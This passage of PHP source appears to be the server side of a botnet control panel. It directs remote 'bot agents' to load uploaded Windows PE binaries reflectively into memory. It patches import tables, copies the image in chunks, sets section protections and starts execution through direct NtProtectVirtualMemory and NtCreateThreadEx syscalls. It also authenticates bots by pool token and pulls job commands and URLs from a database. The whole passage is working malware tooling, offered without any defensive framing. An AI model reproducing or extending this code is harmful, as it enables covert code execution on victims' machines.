        [SMAP_ARG_IMM, SMAP_NT_PROCESS],
        [SMAP_ARG_INOUT, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_INOUT, '2048'],
        [SMAP_ARG_IMM, (string)SMAP_MEM_CR],
        [SMAP_ARG_IMM, (string)SMAP_PAGE_RW],
    ]);
}

function smap_exp_next(string $dir, array $st): string {
    if (empty($st['exp_dlls'])) {
        foreach (smap_fwd_missing($st) as $m) {
            $st['exp_dlls'][] = $m;
        }
    }
    if (empty($st['exp_dlls'])) {
        $miss = smap_patch_iat($st);
        if ($miss !== '') {
            smap_log('iat ' . $miss);
            return smap_enc_error(7, 'iat');
        }
        $st['step'] = 'copy';
        $st['off'] = 0;
        smap_save($dir, $st, $st['buf']);
        return smap_copy_next($dir, $st);
    }
    $dll = $st['exp_dlls'][0];
    if (smap_is_apiset((string)$dll)) {
        array_shift($st['exp_dlls']);
        smap_save($dir, $st);
        return smap_exp_next($dir, $st);
    }
    $mod = smap_mod($st['hello'], $dll);
    if (!$mod) {
        return smap_load_begin($dir, $st, $dll);
    }
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'exp_hdr';
    $st['exp_cur'] = $dll;
    smap_save($dir, $st, $st['buf']);
    return smap_enc_memread($id, $mod['base'], 0x400);
}

function smap_copy_next(string $dir, array $st): string {
    $buf = $st['buf'] ?? '';
    $off = (int)$st['off'];
    $size = strlen($buf);
    while ($off < $size && $buf[$off] === "\0") {
        $off++;
    }
    if ($off >= $size) {
        $st['step'] = 'prot';
        $st['si'] = 0;
        $st['off'] = $off;
        smap_save($dir, $st);
        return smap_prot_next($dir, $st);
    }
    $end = min($size, $off + SMAP_CHUNK);
    $chunk = substr($buf, $off, $end - $off);
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'copy';
    $st['off'] = $off;
    smap_save($dir, $st);
    return smap_enc_memcpy($id, smap_add64($st['base'], $off), $chunk);
}

function smap_prot_next(string $dir, array $st): string {
    $secs = $st['sec'] ?? [];
    $i = (int)$st['si'];
    $ssn = smap_ssn($st['hello'], 'NtProtectVirtualMemory');
    while ($i < count($secs)) {
        $s = $secs[$i];
        $vsz = (int)($s['vsz'] ?? 0);
        if ($vsz <= 0) {
            $i++;
            continue;
        }
        $id = smap_next_id($st);
        $st['wait'] = $id;
        $st['step'] = 'prot';
        $st['si'] = $i;
        smap_save($dir, $st);
        return smap_enc_syscall($id, $ssn, [
            [SMAP_ARG_IMM, SMAP_NT_PROCESS],
            [SMAP_ARG_INOUT, smap_add64($st['base'], (int)$s['va'])],
            [SMAP_ARG_INOUT, (string)$vsz],
            [SMAP_ARG_IMM, (string)smap_sec_prot((int)$s['ch'])],
            [SMAP_ARG_INOUT, '0'],
        ]);
    }
    return smap_run_entry($dir, $st);
}

function smap_run_entry(string $dir, array $st): string {
    $entry = smap_add64($st['base'], (int)$st['entry']);
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'run';
    smap_save($dir, $st);
    if (!empty($st['dll'])) {
        return smap_enc_call($id, $entry, [
            [SMAP_ARG_IMM, $st['base']],
            [SMAP_ARG_IMM, '1'],
            [SMAP_ARG_IMM, '0'],
        ]);
    }
    $ssn = smap_ssn($st['hello'], 'NtCreateThreadEx');
    if ($ssn === 0) {
        return smap_enc_call($id, $entry, []);
    }
    return smap_enc_syscall($id, $ssn, [
        [SMAP_ARG_INOUT, '0'],
        [SMAP_ARG_IMM, (string)SMAP_THREAD_ALL],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, SMAP_NT_PROCESS],
        [SMAP_ARG_IMM, $entry],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
    ]);
}

function smap_bot_handle(PDO $pdo, string $poolTok, callable $p, string $rawIn): void {
    @ini_set('memory_limit', '256M');
    @set_time_limit(180);
    while (ob_get_level() > 0) {
        @ob_end_clean();
    }
    header('Content-Type: application/octet-stream');
    header('Cache-Control: no-store');
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $p('i')) ?? '';
    $jid = preg_replace('/[^0-9]/', '', $p('j')) ?? '';
    $kind = strtolower(trim($p('k')));
    $blob = $rawIn;
    if (strncmp($rawIn, 'M ', 2) === 0) {
        $nl = strpos($rawIn, "\n");
        $line = $nl === false ? $rawIn : substr($rawIn, 0, $nl);
        $blob = $nl === false ? '' : substr($rawIn, $nl + 1);
        $parts = preg_split('/\s+/', trim($line)) ?: [];
        if (count($parts) >= 4) {
            $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)$parts[1]) ?? '';
            $jid = preg_replace('/[^0-9]/', '', (string)$parts[2]) ?? '';
            $kind = strtolower(trim((string)$parts[3]));
        }
    }
    if ($aid === '' || $jid === '') {
        echo smap_enc_error(1, 'args');
        return;
    }
    $chk = $pdo->prepare("SELECT 1 FROM bot_agents WHERE id = ? AND pool_token = ? LIMIT 1");
    $chk->execute([$aid, $poolTok]);
    if (!$chk->fetchColumn()) {
        echo smap_enc_error(1, 'agent');
        return;
    }
    if (function_exists('bot_agent_seen_mark')) {
        bot_agent_seen_mark($aid);
    }
    $dir = smap_sess_dir($aid, $jid);
    if ($kind === 'p') {
        if (strlen($blob) < 0x200 || $blob[0] !== 'M' || $blob[1] !== 'Z') {
            smap_log("pe upload not mz aid=$aid jid=$jid n=" . strlen($blob));
            echo smap_enc_error(1, 'pe');
            return;
        }
        if (smap_pe_load($blob) === null) {
            smap_log("pe upload not pe32+ aid=$aid jid=$jid");
            echo smap_enc_error(1, 'pe32');
            return;
        }
        if (!is_dir($dir)) {
            @mkdir($dir, 0755, true);
        }
        @file_put_contents($dir . '/pe.bin', $blob);
        echo smap_frame(SMAP_T_ACK, '');
        return;
    }
    if ($kind === 'h') {
        $hello = smap_dec_hello($blob);
        if (!$hello) {
            smap_log("hello decode fail aid=$aid jid=$jid n=" . strlen($blob));
            echo smap_enc_error(1, 'hello');
            return;
        }
        $stj = $pdo->prepare("SELECT command FROM bot_jobs WHERE id = ? AND agent_id = ? LIMIT 1");
        $stj->execute([(int)$jid, $aid]);
        $cmd = (string)($stj->fetchColumn() ?: '');
        $url = '';
        $j = json_decode($cmd, true);
        if (is_array($j)) {
            $url = (string)($j['url'] ?? '');
        }
        if (function_exists('bot_resolve_dex_url') && $url !== '') {
            $r = bot_resolve_dex_url($url);
            if (!empty($r['url'])) {
                $url = (string)$r['url'];
            }
        }
        echo smap_start($dir, $hello, $url);
        return;
    }
    $st = smap_load($dir);
    if (!$st) {
        echo smap_enc_error(1, 'sess');
        return;
    }
    echo smap_advance($dir, $st, smap_dec_result($blob));
}
